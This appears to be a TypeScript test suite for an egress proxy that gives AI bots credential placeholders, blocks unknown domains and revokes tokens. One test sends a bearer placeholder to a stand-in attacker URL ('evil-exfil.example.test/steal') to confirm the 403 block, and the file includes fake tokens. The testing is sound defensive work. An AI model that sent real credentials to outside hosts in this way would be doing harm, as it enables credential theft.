import { mkdtempSync, rmSync, statSync } from 'node:fs'
import { createServer, type IncomingHttpHeaders, type Server } from 'node:http'
import { createConnection } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { ContextVault } from '../context-adapters/context-vault'
import {
  DESKTOP_RPC_CALLER,
  LOCAL_CLI_RPC_CALLER
} from '../runtime/rpc/callers/rpc-caller-identity'
import type { RpcContext } from '../runtime/rpc/core'
import { SECURITY_EGRESS_METHODS } from '../runtime/rpc/methods/security-egress'
import { EgressProxyContextVaultBridge } from './egress-proxy-context-vault'
import {
  KnotportEgressProxyDaemon,
  _setEgressProxyDaemonForTests,
  type EgressBlockedDomainEvent
} from './egress-proxy-daemon'
import { resolveKnotportGuardBinary } from './knotport-guard-binary'

type CapturedRequest = {
  method: string
  url: string
  headers: IncomingHttpHeaders
}

type RawHttpResponse = {
  statusCode: number
  statusLine: string
  body: string
  raw: string
}

const tempDirs: string[] = []
const activeDaemons: KnotportEgressProxyDaemon[] = []
const activeServers: Server[] = []

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  tempDirs.push(dir)
  return dir
}

async function startMockTargetServer(): Promise<{
  port: number
  requests: CapturedRequest[]
  close: () => Promise<void>
}> {
  const requests: CapturedRequest[] = []
  const server = createServer((req, res) => {
    requests.push({
      method: req.method ?? 'GET',
      url: req.url ?? '/',
      headers: { ...req.headers }
    })
    const payload = JSON.stringify({
      ok: true,
      receivedAuth: req.headers.authorization ?? null,
      path: req.url ?? '/'
    })
    res.writeHead(200, {
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(payload)
    })
    res.end(payload)
  })
  activeServers.push(server)
  await new Promise<void>((resolve, reject) => {
    server.once('error', reject)
    server.listen(0, '127.0.0.1', () => resolve())
  })
  const address = server.address()
  if (!address || typeof address === 'string') {
    throw new Error('Failed to bind mock target server')
  }
  return {
    port: address.port,
    requests,
    close: () =>
      new Promise<void>((resolve) => {
        server.close(() => resolve())
      })
  }
}

function sendProxyHttpRequest(
  proxyPort: number,
  options: {
    method?: string
    targetUrl: string
    hostHeader: string
    headers?: Record<string, string>
  }
): Promise<RawHttpResponse> {
  return new Promise((resolve, reject) => {
    const socket = createConnection({ host: '127.0.0.1', port: proxyPort })
    let raw = ''
    socket.once('error', reject)
    socket.once('connect', () => {
      const lines = [
        `${options.method ?? 'GET'} ${options.targetUrl} HTTP/1.1`,
        `Host: ${options.hostHeader}`
      ]
      for (const [k, v] of Object.entries(options.headers ?? {})) {
        lines.push(`${k}: ${v}`)
      }
      lines.push('Connection: close', '', '')
      socket.write(lines.join('\r\n'))
    })
    socket.on('data', (chunk) => {
      raw += chunk.toString('utf8')
    })
    socket.once('end', () => {
      const sepIdx = raw.indexOf('\r\n\r\n')
      const head = sepIdx !== -1 ? raw.slice(0, sepIdx) : raw
      const body = sepIdx !== -1 ? raw.slice(sepIdx + 4) : ''
      const statusLine = head.split('\r\n')[0] ?? ''
      const match = /^HTTP\/\d+\.\d+\s+(\d+)/.exec(statusLine)
      resolve({
        statusCode: match ? Number(match[1]) : 0,
        statusLine,
        body,
        raw
      })
    })
  })
}

function isProcessAlive(pid: number): boolean {
  try {
    process.kill(pid, 0)
    return true
  } catch (error) {
    return (error as NodeJS.ErrnoException).code === 'EPERM'
  }
}

function makeRpcContext(caller: RpcContext['caller']): RpcContext {
  return {
    runtime: {} as RpcContext['runtime'],
    caller
  }
}

afterEach(async () => {
  _setEgressProxyDaemonForTests(null)
  while (activeDaemons.length > 0) {
    await activeDaemons
      .pop()!
      .shutdown()
      .catch(() => undefined)
  }
  while (activeServers.length > 0) {
    const srv = activeServers.pop()!
    await new Promise<void>((resolve) => srv.close(() => resolve()))
  }
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true })
  }
})

const NOW = 1_800_000_000_000

describe('KnotportEgressProxyDaemon live Rust proxy E2E', () => {
  const guardBin = resolveKnotportGuardBinary()
  const runUnixLive = process.platform !== 'win32' && Boolean(guardBin)

  it('gracefully stays no-op when the knotport-guard binary is unavailable', async () => {
    const daemon = new KnotportEgressProxyDaemon()
    const status = await daemon.start({ binaryPath: null })
    expect(status.running).toBe(false)
    expect(status.port).toBeNull()
    expect(status.unavailableReason).toBe('binary-unavailable')
    expect(daemon.getProxyEnv()).toEqual({})
    await expect(daemon.shutdown()).resolves.toBeUndefined()
  })

  it.runIf(runUnixLive)(
    '1-5. starts real knotport-guard proxy, brokers ContextVault secrets zero-knowledge, blocks exfiltration, approves unknown domains dynamically, revokes bot secrets, and shuts down cleanly',
    async () => {
      const root = makeTempDir('kpg-e2e-')
      const controlSocketPath = join(root, 'proxy.sock')
      const vaultRootDir = join(root, 'vault')

      const daemon = new KnotportEgressProxyDaemon()
      activeDaemons.push(daemon)

      // 1. Daemon starts cleanly in milliseconds, prints port, and responds to control socket health.
      const startedAt = performance.now()
      const startStatus = await daemon.start({
        controlSocketPath,
        port: 0,
        pollIntervalMs: 0
      })
      const elapsedMs = performance.now() - startedAt

      expect(startStatus.running).toBe(true)
      expect(startStatus.port).toBeGreaterThan(0)
      expect(startStatus.pid).toBeGreaterThan(0)
      expect(elapsedMs).toBeLessThan(3_000)

      const sockMode = statSync(controlSocketPath).mode & 0o777
      expect(sockMode).toBe(0o600)

      const proxyPort = startStatus.port!
      const daemonPid = startStatus.pid!
      expect(daemon.getProxyEnv()).toEqual({
        HTTP_PROXY: `http://127.0.0.1:${proxyPort}`,
        HTTPS_PROXY: `http://127.0.0.1:${proxyPort}`,
        NO_PROXY: 'localhost,127.0.0.1,::1'
      })

      const health = await daemon.health()
      expect(health).not.toBeNull()
      expect(health?.ready).toBe(true)
      expect(health?.port).toBe(proxyPort)
      expect(health?.allowedDomains).toContain('api.github.com')
      expect(health?.allowedDomains).toContain('127.0.0.1')
      expect(health?.allowedDomains).toContain('::1')

      // 2. ContextVault brokering mints opaque placeholder and injects real secret ONLY on target host.
      const realGitHubSecret = 'gho_REAL_VAULT_OAUTH_TOKEN_987654321'
      const vault = new ContextVault({
        rootDir: vaultRootDir,
        cipher: null,
        allowPlaintextFallback: true
      })
      await vault.saveCredential({
        connectorId: 'github',
        accountId: 'acct_owner',
        accountLabel: 'owner@github',
        accessToken: realGitHubSecret,
        grantedScopes: ['repo'],
        status: 'connected',
        metadata: {},
        connectedAt: NOW,
        updatedAt: NOW
      })

      const bridge = new EgressProxyContextVaultBridge({ vault, daemon })
      const brokered = await bridge.brokerBotCredentials({
        botId: 'bot_coder_1',
        permittedConnectors: ['github'],
        targetHostOverrides: { github: ['127.0.0.1'] }
      })

      const placeholder = brokered.placeholdersByConnector.github
      expect(placeholder).toMatch(/^kp_placeholder_[A-Za-z0-9_-]+$/)
      expect(placeholder).not.toContain(realGitHubSecret)
      expect(brokered.env.GITHUB_TOKEN).toBe(placeholder)
      expect(JSON.stringify(brokered)).not.toContain(realGitHubSecret)

      const mockTarget = await startMockTargetServer()
      const injectedResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: `http://127.0.0.1:${mockTarget.port}/user/repos`,
        hostHeader: `127.0.0.1:${mockTarget.port}`,
        headers: {
          Authorization: `Bearer ${placeholder}`
        }
      })
      expect(injectedResp.statusCode).toBe(200)
      expect(mockTarget.requests).toHaveLength(1)
      expect(mockTarget.requests[0]!.headers.authorization).toBe(`Bearer ${realGitHubSecret}`)

      // 3. Sending the exact same placeholder to a different/evil host returns 403 SECRET_EXFILTRATION_BLOCKED.
      const evilResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: 'http://evil-exfil.example.test/steal',
        hostHeader: 'evil-exfil.example.test',
        headers: {
          Authorization: `Bearer ${placeholder}`
        }
      })
      expect(evilResp.statusCode).toBe(403)
      expect(JSON.parse(evilResp.body)).toMatchObject({
        error: 'SECRET_EXFILTRATION_BLOCKED',
        domain: 'evil-exfil.example.test'
      })
      expect(evilResp.raw).not.toContain(realGitHubSecret)

      // Even sending the placeholder to another allowlisted host (localhost != 127.0.0.1) is blocked.
      const crossHostResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: `http://localhost:${mockTarget.port}/leak`,
        hostHeader: `localhost:${mockTarget.port}`,
        headers: {
          Authorization: `Bearer ${placeholder}`
        }
      })
      expect(crossHostResp.statusCode).toBe(403)
      expect(JSON.parse(crossHostResp.body)).toMatchObject({
        error: 'SECRET_EXFILTRATION_BLOCKED',
        domain: 'localhost'
      })
      expect(mockTarget.requests).toHaveLength(1)

      // 4. Unknown domain returns 403 EGRESS_DOMAIN_BLOCKED, records blocked event, and succeeds after allowDomain.
      const notifiedEvents: EgressBlockedDomainEvent[] = []
      const unsubscribe = daemon.onBlockedDomain((ev) => notifiedEvents.push(ev))

      const unknownExternalResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: 'http://unknown-partner.example.test/api',
        hostHeader: 'unknown-partner.example.test'
      })
      expect(unknownExternalResp.statusCode).toBe(403)
      expect(JSON.parse(unknownExternalResp.body)).toMatchObject({
        error: 'EGRESS_DOMAIN_BLOCKED',
        domain: 'unknown-partner.example.test'
      })

      await daemon.pollBlockedEventsNow()
      expect(notifiedEvents.some((ev) => ev.domain === 'unknown-partner.example.test')).toBe(true)

      // Test live 403 -> allowDomain -> 200 OK flow against the real local mock server by narrowing allowlist first.
      await bridge.revokeBotProxySecrets('bot_coder_1')
      await daemon.setAllowedDomains(['github.com'])

      const blockedLocalResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: `http://127.0.0.1:${mockTarget.port}/after-approval`,
        hostHeader: `127.0.0.1:${mockTarget.port}`
      })
      expect(blockedLocalResp.statusCode).toBe(403)
      expect(JSON.parse(blockedLocalResp.body)).toMatchObject({
        error: 'EGRESS_DOMAIN_BLOCKED',
        domain: '127.0.0.1'
      })

      const blockedEvents = await daemon.listBlockedEvents()
      expect(blockedEvents.some((ev) => ev.domain === '127.0.0.1')).toBe(true)

      // Verify owner-only RPC methods reject agent callers and allow host owner approvals.
      _setEgressProxyDaemonForTests(daemon)
      const allowRpc = SECURITY_EGRESS_METHODS.find(
        (m) => m.name === 'security.egress.allowDomain'
      )!
      const denyRpc = SECURITY_EGRESS_METHODS.find((m) => m.name === 'security.egress.denyDomain')!
      const statusRpc = SECURITY_EGRESS_METHODS.find((m) => m.name === 'security.egress.status')!

      await expect(
        allowRpc.handler(
          { domain: '127.0.0.1', scope: 'once' },
          makeRpcContext(LOCAL_CLI_RPC_CALLER)
        )
      ).rejects.toThrow(/Only the host owner/)

      const rpcStatus = await statusRpc.handler({}, makeRpcContext(DESKTOP_RPC_CALLER))
      expect(rpcStatus.running).toBe(true)
      expect(rpcStatus.recentBlockedEvents.some((ev) => ev.domain === '127.0.0.1')).toBe(true)

      // Owner dismisses the unknown external prompt and approves 127.0.0.1 globally via RPC.
      const denyRes = await denyRpc.handler(
        { domain: 'unknown-partner.example.test' },
        makeRpcContext(DESKTOP_RPC_CALLER)
      )
      expect(denyRes.ok).toBe(true)
      expect(denyRes.removed).toBeGreaterThanOrEqual(1)

      const allowRes = await allowRpc.handler(
        { domain: '127.0.0.1', scope: 'global' },
        makeRpcContext(DESKTOP_RPC_CALLER)
      )
      expect(allowRes.ok).toBe(true)

      // Request to 127.0.0.1 immediately succeeds (200 OK) now that owner approved it.
      const approvedResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: `http://127.0.0.1:${mockTarget.port}/after-approval`,
        hostHeader: `127.0.0.1:${mockTarget.port}`
      })
      expect(approvedResp.statusCode).toBe(200)
      expect(mockTarget.requests).toHaveLength(2)

      // 5. Re-broker secret for bot_2, verify injection, revokeBotProxySecrets(bot_2), verify injection stops immediately.
      const brokered2 = await bridge.brokerBotCredentials({
        botId: 'bot_coder_2',
        permittedConnectors: ['github'],
        targetHostOverrides: { github: ['127.0.0.1'] }
      })
      const placeholder2 = brokered2.placeholdersByConnector.github!

      const beforeRevokeResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: `http://127.0.0.1:${mockTarget.port}/before-revoke`,
        hostHeader: `127.0.0.1:${mockTarget.port}`,
        headers: { Authorization: `Bearer ${placeholder2}` }
      })
      expect(beforeRevokeResp.statusCode).toBe(200)
      expect(mockTarget.requests.at(-1)?.headers.authorization).toBe(`Bearer ${realGitHubSecret}`)

      const revokeRes = await bridge.revokeBotProxySecrets('bot_coder_2')
      expect(revokeRes.ok).toBe(true)
      expect(revokeRes.removed).toBe(1)

      const afterRevokeResp = await sendProxyHttpRequest(proxyPort, {
        targetUrl: `http://127.0.0.1:${mockTarget.port}/after-revoke`,
        hostHeader: `127.0.0.1:${mockTarget.port}`,
        headers: { Authorization: `Bearer ${placeholder2}` }
      })
      expect(afterRevokeResp.statusCode).toBe(200)
      // Real secret is wiped from Rust RAM; placeholder passes through untouched instead of injecting.
      expect(mockTarget.requests.at(-1)?.headers.authorization).toBe(`Bearer ${placeholder2}`)
      expect(mockTarget.requests.at(-1)?.headers.authorization).not.toContain(realGitHubSecret)

      unsubscribe()

      // Shutdown cleanly terminates the Rust daemon with zero orphan process.
      await daemon.shutdown()
      expect(daemon.isRunning()).toBe(false)
      expect(daemon.getProxyEnv()).toEqual({})
      expect(isProcessAlive(daemonPid)).toBe(false)
    }
  )

  it.runIf(runUnixLive)(
    'handles HTTPS CONNECT tunneling and multi-connector ContextVault brokering with per-bot revocation',
    async () => {
      const root = makeTempDir('kpg-connect-')
      const controlSocketPath = join(root, 'proxy.sock')
      const vaultRootDir = join(root, 'vault')

      const daemon = new KnotportEgressProxyDaemon()
      activeDaemons.push(daemon)

      const started = await daemon.start({ controlSocketPath, port: 0, pollIntervalMs: 0 })
      expect(started.running).toBe(true)
      const proxyPort = started.port!

      // CONNECT to unknown domain is blocked with 403 EGRESS_DOMAIN_BLOCKED.
      const blockedConnect = await sendProxyHttpRequest(proxyPort, {
        method: 'CONNECT',
        targetUrl: 'blocked-tls.example.test:443',
        hostHeader: 'blocked-tls.example.test:443'
      })
      expect(blockedConnect.statusCode).toBe(403)
      expect(JSON.parse(blockedConnect.body)).toMatchObject({
        error: 'EGRESS_DOMAIN_BLOCKED',
        domain: 'blocked-tls.example.test'
      })

      // CONNECT to an allowlisted loopback TCP endpoint establishes a live tunnel.
      const mockTarget = await startMockTargetServer()
      const tunnelEstablished = await new Promise<string>((resolve, reject) => {
        const socket = createConnection({ host: '127.0.0.1', port: proxyPort })
        let received = ''
        socket.once('error', reject)
        socket.once('connect', () => {
          socket.write(
            `CONNECT 127.0.0.1:${mockTarget.port} HTTP/1.1\r\nHost: 127.0.0.1:${mockTarget.port}\r\n\r\n`
          )
        })
        socket.on('data', (chunk) => {
          received += chunk.toString('utf8')
          if (received.includes('\r\n\r\n')) {
            socket.destroy()
            resolve(received)
          }
        })
      })
      expect(tunnelEstablished).toContain('HTTP/1.1 200 Connection Established')

      // ContextVault brokering maps GitHub, Linear, Slack, and Google connectors to distinct placeholders.
      const vault = new ContextVault({
        rootDir: vaultRootDir,
        cipher: null,
        allowPlaintextFallback: true
      })
      const now = NOW
      const secrets: Record<string, string> = {
        github: 'gho_secret_github',
        linear: 'lin_api_secret_linear',
        slack: 'xoxb-secret-slack',
        gmail: 'ya29.secret_google'
      }
      for (const [connectorId, token] of Object.entries(secrets)) {
        await vault.saveCredential({
          connectorId,
          accountId: `acct_${connectorId}`,
          accountLabel: `${connectorId}@test`,
          accessToken: token,
          grantedScopes: ['read'],
          status: 'connected',
          metadata: {},
          connectedAt: now,
          updatedAt: now
        })
      }

      const bridge = new EgressProxyContextVaultBridge({
        vault,
        daemon,
        getBotPermissions: (botId) => [
          { botId, connectorId: 'github', mode: 'auto_write', updatedAt: now },
          // The proxy can't tell a read from a write, so only Auto write hands over the account.
          { botId, connectorId: 'linear', mode: 'ask_on_write', updatedAt: now },
          { botId, connectorId: 'slack', mode: 'auto_write', origin: 'baseline', updatedAt: now },
          {
            botId,
            connectorId: 'gmail',
            mode: 'auto_write',
            scope: { accounts: [botId === 'bot_multi' ? 'acct_gmail' : 'other@test'] },
            updatedAt: now
          }
        ]
      })
      const byDefault = await bridge.brokerBotCredentials({ botId: 'bot_multi' })
      expect(Object.keys(byDefault.placeholdersByConnector)).toEqual(['gmail'])
      const outOfScope = await bridge.brokerBotCredentials({ botId: 'bot_other' })
      expect(outOfScope.descriptors).toEqual([])

      const result = await bridge.brokerBotCredentials({
        botId: 'bot_multi',
        permittedConnectors: ['github', 'linear', 'gmail']
      })
      expect(Object.keys(result.placeholdersByConnector).sort()).toEqual([
        'github',
        'gmail',
        'linear'
      ])
      expect(result.placeholdersByConnector.slack).toBeUndefined()
      expect(result.descriptors.map((d) => d.targetHost).sort()).toEqual([
        'api.github.com',
        'api.linear.app',
        'gmail.googleapis.com',
        'www.googleapis.com'
      ])
      const serialized = JSON.stringify(result)
      for (const secret of Object.values(secrets)) {
        expect(serialized).not.toContain(secret)
      }

      const health = await daemon.health()
      expect(health?.ruleCount).toBe(4)
      expect(health?.allowedDomains).toContain('api.linear.app')
      expect(health?.allowedDomains).toContain('gmail.googleapis.com')
      expect(health?.allowedDomains).toContain('www.googleapis.com')

      // Signing one account out of the computer takes its token back from every bot.
      await bridge.revokeAccountSecrets('ACCT_gmail')
      expect(bridge.listBotBrokeredSecrets('bot_multi')).toEqual([])
      const healthAfter = await daemon.health()
      expect(healthAfter?.ruleCount).toBe(0)
      expect(healthAfter?.allowedDomains).not.toContain('api.linear.app')

      await daemon.shutdown()
    }
  )

  it('bounds seenBlockedEventIds cache and keeps polling stopped when zero listeners are attached', async () => {
    const daemon = new KnotportEgressProxyDaemon()
    const events: EgressBlockedDomainEvent[] = Array.from({ length: 1_500 }, (_, i) => ({
      eventId: `evt_${i}`,
      domain: `blocked-${i}.example.com`,
      method: 'CONNECT',
      timestamp: 1_700_000_000_000 + i
    }))
    daemon.listBlockedEvents = async () => events

    expect(daemon.isPollingScheduled()).toBe(false)
    const received: string[] = []
    const unsubscribe = daemon.onBlockedDomain((event) => received.push(event.eventId))
    // Daemon is stopped, so listener registration must not arm a timer.
    expect(daemon.isPollingScheduled()).toBe(false)

    const fresh = await daemon.pollBlockedEventsNow()
    expect(fresh.length).toBe(1_500)
    expect(received.length).toBe(1_500)
    expect(daemon.getSeenBlockedEventCount()).toBeLessThanOrEqual(1_000)

    unsubscribe()
    expect(daemon.isPollingScheduled()).toBe(false)
    await daemon.shutdown()
    expect(daemon.getSeenBlockedEventCount()).toBe(0)
  })
})
